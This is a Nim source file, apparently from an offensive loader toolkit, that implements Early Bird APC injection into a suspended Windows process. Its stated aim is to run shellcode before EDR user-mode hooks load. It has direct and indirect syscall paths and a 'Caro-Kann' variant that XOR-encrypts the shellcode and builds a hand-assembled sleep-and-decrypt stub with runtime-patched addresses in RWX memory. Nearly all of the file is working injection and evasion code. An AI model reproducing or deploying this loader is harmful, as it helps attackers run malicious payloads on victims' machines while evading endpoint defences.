#═══════════════════════════════════════════════════════════════
# EARLY BIRD APC INJECTION
#═══════════════════════════════════════════════════════════════
# Classic pre-EDR injection: spawn target suspended, queue a user
# APC on its main thread, then resume. When the thread hits its
# first alertable wait inside LdrpInitialize → NtTestAlert, the
# APC fires BEFORE most EDR DLLs finish installing user-mode
# hooks. Shellcode therefore runs before meaningful EDR telemetry.
#
# How it works:
#  1. Allocate RW memory in the suspended child process
#  2. Write shellcode into the remote allocation
#  3. Flip protection to RX
#  4. NtQueueApcThread(hThread, shellcodeAddr, NULL, NULL, NULL)
#  5. NtResumeThread — APC fires on first NtTestAlert during
#     LdrpInitialize, before EDR DllMain callbacks complete
#
# Notes:
#  - Shellcode must be position-independent. It receives three
#    NULL APC args (ApcRoutine signature), which is standard for
#    loader payloads.
#  - No CFG-disable attribute required. Early Bird uses the
#    normal KiUserApcDispatcher path, which CFG allows.
#  - Receives hProcess/hThread from execution.nim so PPID spoofing
#    and BNDM (via spawn_attrs.spawnSuspended) are transparently
#    supported.
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_EARLY_BIRD:

    proc earlyBirdInject(hProcess: HANDLE, hThread: HANDLE, shellcode: openArray[byte]): bool =
      ## Early Bird APC injection orchestration.
      ## Allocates + writes + protects shellcode in the suspended child,
      ## queues a user APC on the main thread, then resumes it.
      if shellcode.len == 0:
        when defined(VERBOSE):
          echo "[!] Early Bird: empty shellcode"
        return false

      var remoteAddr: pointer = nil

      # Step 1: Allocate RW memory in remote process for shellcode
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var baseAddr: PVOID = nil
        var regionSize: SIZE_T = cast[SIZE_T](shellcode.len)

        let allocStatus = NtAllocateVirtualMemory(
          hProcess,
          addr baseAddr,
          0,
          addr regionSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if allocStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {allocStatus:#x}"
          return false

        remoteAddr = baseAddr
        when defined(VERBOSE):
          echo &"[+] NtAllocateVirtualMemory: {cast[uint](remoteAddr).toHex} ({shellcode.len} bytes)"
      else:
        remoteAddr = VirtualAllocEx(
          hProcess, nil, shellcode.len, MEM_RESERVE or MEM_COMMIT, PAGE_READWRITE
        )
        if remoteAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo &"[+] VirtualAllocEx: {cast[uint](remoteAddr).toHex} ({shellcode.len} bytes)"

      # Step 2: Write shellcode into the remote allocation
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var bytesWritten: SIZE_T
        let writeStatus = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](remoteAddr),
          unsafeAddr shellcode[0],
          cast[SIZE_T](shellcode.len),
          addr bytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](remoteAddr),
          unsafeAddr shellcode[0],
          shellcode.len,
          nil,
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote shellcode to remote process ({shellcode.len} bytes)"

      # Step 3: Flip protection RW → RX
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var protectBase: PVOID = cast[PVOID](remoteAddr)
        var protectSize: SIZE_T = cast[SIZE_T](shellcode.len)
        var oldProtect: ULONG = 0
        let protectStatus = NtProtectVirtualMemory(
          hProcess,
          addr protectBase,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if protectStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory failed: {protectStatus:#x}"
          return false
      else:
        var oldProtectWinapi: DWORD = 0
        if VirtualProtectEx(
          hProcess,
          cast[LPVOID](remoteAddr),
          shellcode.len,
          PAGE_EXECUTE_READ,
          addr oldProtectWinapi
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx failed: {GetLastError().toHex}"
          return false

      # Step 4: Queue user APC — shellcode is the APC routine
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let apcStatus = NtQueueApcThread(
          hThread,
          cast[PVOID](remoteAddr),
          nil, nil, nil
        )
        if apcStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueueApcThread failed: {apcStatus:#x}"
          return false
      else:
        if QueueUserAPC(
          cast[PAPCFUNC](remoteAddr),
          hThread,
          cast[ULONG_PTR](0)
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] QueueUserAPC failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo &"[+] APC queued at {cast[uint](remoteAddr).toHex}"

      # Step 5: Resume thread — APC fires during LdrpInitialize's NtTestAlert,
      # before EDR DllMain telemetry completes
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let resumeStatus = NtResumeThread(hThread, nil)
        if resumeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {resumeStatus:#x}"
          return false
      else:
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo "[+] Early Bird injection complete — shellcode executes before EDR hooks install"

      return true

    #═══════════════════════════════════════════════════════════════
    # EARLY BIRD + CARO-KANN (external, egg-patched static stub)
    #═══════════════════════════════════════════════════════════════
    when USE_CARO_KANN:
      proc buildEarlyBirdCaroKannStub(shellcodeLen: uint32, xorKey: uint32,
                                      sleepMs: uint32): seq[byte] =
        ## Stub structure (runs as APC routine in remote process):
        ##   1. Stack align + shadow space
        ##   2. Sleep(sleepMs)         — memory scan evasion
        ##   3. XOR decrypt shellcode in-place (byte-wise, rotating key)
        ##   4. jmp <decrypted_shellcode>
        ## Eggs:
        ##   0x1111111111111111 — Sleep address (kernel32)
        ##   0x2222222222222222 — encrypted shellcode remote address
        ##   0x3333333333333333 — decrypted shellcode remote address (same as 0x22)
        var stub = newSeq[byte](128)
        var pos = 0

        # sub rsp, 28h (shadow space + alignment)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0x83; inc pos
        stub[pos] = 0xEC; inc pos
        stub[pos] = 0x28; inc pos

        # mov rcx, sleepMs
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xC7; inc pos
        stub[pos] = 0xC1; inc pos
        stub[pos] = byte(sleepMs and 0xFF); inc pos
        stub[pos] = byte((sleepMs shr 8) and 0xFF); inc pos
        stub[pos] = byte((sleepMs shr 16) and 0xFF); inc pos
        stub[pos] = byte((sleepMs shr 24) and 0xFF); inc pos

        # mov rax, <Sleep_addr> — EGG1 (0x11 × 8)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xB8; inc pos
        for _ in 0 ..< 8:
          stub[pos] = 0x11; inc pos
        # call rax
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xD0; inc pos

        # add rsp, 28h
        stub[pos] = 0x48; inc pos
        stub[pos] = 0x83; inc pos
        stub[pos] = 0xC4; inc pos
        stub[pos] = 0x28; inc pos

        # mov rdi, <encrypted_shellcode_addr> — EGG2 (0x22 × 8)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xBF; inc pos
        for _ in 0 ..< 8:
          stub[pos] = 0x22; inc pos

        # mov rcx, shellcodeLen
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xC7; inc pos
        stub[pos] = 0xC1; inc pos
        stub[pos] = byte(shellcodeLen and 0xFF); inc pos
        stub[pos] = byte((shellcodeLen shr 8) and 0xFF); inc pos
        stub[pos] = byte((shellcodeLen shr 16) and 0xFF); inc pos
        stub[pos] = byte((shellcodeLen shr 24) and 0xFF); inc pos

        # mov eax, xorKey
        stub[pos] = 0xB8; inc pos
        stub[pos] = byte(xorKey and 0xFF); inc pos
        stub[pos] = byte((xorKey shr 8) and 0xFF); inc pos
        stub[pos] = byte((xorKey shr 16) and 0xFF); inc pos
        stub[pos] = byte((xorKey shr 24) and 0xFF); inc pos

        # xor byte [rdi], al
        stub[pos] = 0x30; inc pos
        stub[pos] = 0x07; inc pos
        # ror eax, 8
        stub[pos] = 0xC1; inc pos
        stub[pos] = 0xC8; inc pos
        stub[pos] = 0x08; inc pos
        # inc rdi
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xC7; inc pos
        # dec rcx
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xC9; inc pos
        # jnz xor_loop (back 13 bytes)
        stub[pos] = 0x75; inc pos
        stub[pos] = 0xF3; inc pos

        # mov rax, <shellcode_addr> — EGG3 (0x33 × 8)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xB8; inc pos
        for _ in 0 ..< 8:
          stub[pos] = 0x33; inc pos

        # jmp rax (one-way jump; shellcode owns the thread)
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xE0; inc pos

        stub.setLen(pos)
        return stub

      proc patchEarlyBirdStub(stub: var seq[byte], sleepAddr: uint64,
                              encAddr: uint64) =
        ## Patch EGG1/2/3 placeholders with runtime addresses
        template patchQword(marker: byte, value: uint64) =
          for i in 0 ..< stub.len - 7:
            if stub[i] == marker and stub[i+1] == marker and
               stub[i+2] == marker and stub[i+3] == marker and
               stub[i+4] == marker and stub[i+5] == marker and
               stub[i+6] == marker and stub[i+7] == marker:
              stub[i+0] = byte(value and 0xFF)
              stub[i+1] = byte((value shr 8) and 0xFF)
              stub[i+2] = byte((value shr 16) and 0xFF)
              stub[i+3] = byte((value shr 24) and 0xFF)
              stub[i+4] = byte((value shr 32) and 0xFF)
              stub[i+5] = byte((value shr 40) and 0xFF)
              stub[i+6] = byte((value shr 48) and 0xFF)
              stub[i+7] = byte((value shr 56) and 0xFF)
              break
        patchQword(0x11'u8, sleepAddr)
        patchQword(0x22'u8, encAddr)
        patchQword(0x33'u8, encAddr)  # shellcode decrypts in-place

    #═══════════════════════════════════════════════════════════════
    # EARLY BIRD + CARO-KANN (external, egg-patched static stub)
    #═══════════════════════════════════════════════════════════════
    when USE_CARO_KANN:
      proc earlyBirdInjectCaro(hProcess: HANDLE, hThread: HANDLE,
                               shellcode: openArray[byte], sleepMs: uint32): bool =
        ## Caro-Kann-protected Early Bird injection. Encrypts shellcode, writes
        ## it + a decryptor stub into the remote process, queues the stub as
        ## an APC on the suspended main thread. On resume, stub sleeps,
        ## decrypts, and jumps into the shellcode.
        if shellcode.len == 0:
          when defined(VERBOSE):
            echo "[!] Early Bird + Caro-Kann: empty shellcode"
          return false

        randomize()
        let xorKey = cast[uint32](rand(high(int)))
        let scSeq = @shellcode

        # Byte-wise rotating XOR matches buildEarlyBirdCaroKannStub's decryptor
        var encryptedSc = newSeq[byte](scSeq.len)
        let k0 = byte(xorKey and 0xFF)
        let k1 = byte((xorKey shr 8) and 0xFF)
        let k2 = byte((xorKey shr 16) and 0xFF)
        let k3 = byte((xorKey shr 24) and 0xFF)
        for i in 0 ..< scSeq.len:
          let kb =
            case i mod 4:
            of 0: k0
            of 1: k1
            of 2: k2
            else: k3
          encryptedSc[i] = scSeq[i] xor kb

        when defined(VERBOSE):
          echo &"[+] Caro encryption: {encryptedSc.len} bytes (XOR key: 0x{xorKey:08X})"

        # Step 1: Allocate RW in remote for encrypted shellcode
        let remoteScAddr = VirtualAllocEx(
          hProcess, nil, encryptedSc.len,
          MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE
        )
        if remoteScAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx (shellcode) failed: {GetLastError().toHex}"
          return false

        # Step 2: Write encrypted shellcode
        if WriteProcessMemory(
          hProcess, cast[LPVOID](remoteScAddr),
          unsafeAddr encryptedSc[0], encryptedSc.len, nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (shellcode) failed: {GetLastError().toHex}"
          return false

        # Pre-flip shellcode region to RWX. The egg-patched static stub
        # decrypts in-place and jumps directly into the region, so it must
        # be executable before the jump fires.
        var oldProtectSc: DWORD = 0
        if VirtualProtectEx(
          hProcess, cast[LPVOID](remoteScAddr),
          encryptedSc.len, PAGE_EXECUTE_READWRITE, addr oldProtectSc
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx (shellcode RWX) failed: {GetLastError().toHex}"
          return false

        # Step 3: Build egg-patched static decryptor stub
        var stub = buildEarlyBirdCaroKannStub(
          cast[uint32](encryptedSc.len), xorKey, sleepMs
        )
        let sleepAddr64 = cast[uint64](
          GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep")
        )
        let encAddr64 = cast[uint64](remoteScAddr)
        patchEarlyBirdStub(stub, sleepAddr64, encAddr64)

        when defined(VERBOSE):
          echo &"[+] Built Caro stub: {stub.len} bytes"

        # Step 4: Allocate RW in remote for stub, write, then flip to RX
        let remoteStubAddr = VirtualAllocEx(
          hProcess, nil, stub.len,
          MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE
        )
        if remoteStubAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx (stub) failed: {GetLastError().toHex}"
          return false

        if WriteProcessMemory(
          hProcess, cast[LPVOID](remoteStubAddr),
          unsafeAddr stub[0], stub.len, nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (stub) failed: {GetLastError().toHex}"
          return false

        var oldProtect: DWORD = 0
        if VirtualProtectEx(
          hProcess, cast[LPVOID](remoteStubAddr),
          stub.len, PAGE_EXECUTE_READ, addr oldProtect
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx (stub) failed: {GetLastError().toHex}"
          return false

        # Step 5: Queue APC pointing to the stub
        if QueueUserAPC(
          cast[PAPCFUNC](remoteStubAddr), hThread, cast[ULONG_PTR](0)
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] QueueUserAPC failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo &"[+] APC queued at stub {cast[uint](remoteStubAddr).toHex}"

        # Step 6: Resume thread — APC fires during LdrpInitialize, stub
        # sleeps, decrypts shellcode, and jumps into it.
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo "[+] Early Bird + Caro injection complete"

        return true
